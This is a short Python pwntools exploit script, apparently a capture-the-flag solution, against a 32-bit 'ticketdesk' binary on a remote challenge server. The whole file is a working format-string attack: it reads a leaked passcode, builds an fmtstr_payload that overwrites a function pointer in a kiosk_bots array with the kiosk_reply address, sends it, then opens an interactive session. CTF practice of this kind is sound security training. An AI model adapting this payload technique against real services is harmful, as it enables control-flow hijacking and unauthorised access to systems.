from pwn import *

context.arch = 'i386' # the binary is 32-bit

# set this to True to test on my own computer first, after to False to attack the real server
run_on_my_computer = False

KIOSK_BOTS_ADDRESS  = 0x0804c0a0    # address of the first function pointer in the kiosk_bots array
KIOSK_REPLY_ADDRESS = 0x080492e4    # address of the kiosk_reply function

input_offset = 8
addresses_to_overwrite = {KIOSK_BOTS_ADDRESS: KIOSK_REPLY_ADDRESS}

if run_on_my_computer:
    connection = process('./ticketdesk')
else:
    connection = remote('isc2026.root.sx', 12013)

connection.recvuntil(b'service label: ')    # wait for the program to print service label
service_passcode = connection.recvline()    # read passcode (it comes after the text)
service_passcode = service_passcode.strip()

print('passcode: ', service_passcode)

connection.recvuntil(b'ticket> ')   # wait for the program to print ticket prompt

# build the format string payload
payload = fmtstr_payload(
    input_offset,
    addresses_to_overwrite,
    write_size='short')

connection.sendline(payload)    # send the payload as the first ticket 

connection.recvuntil(b'ticket> ')
connection.sendline(service_passcode)   # send the passcode as a normal ticket

connection.interactive()
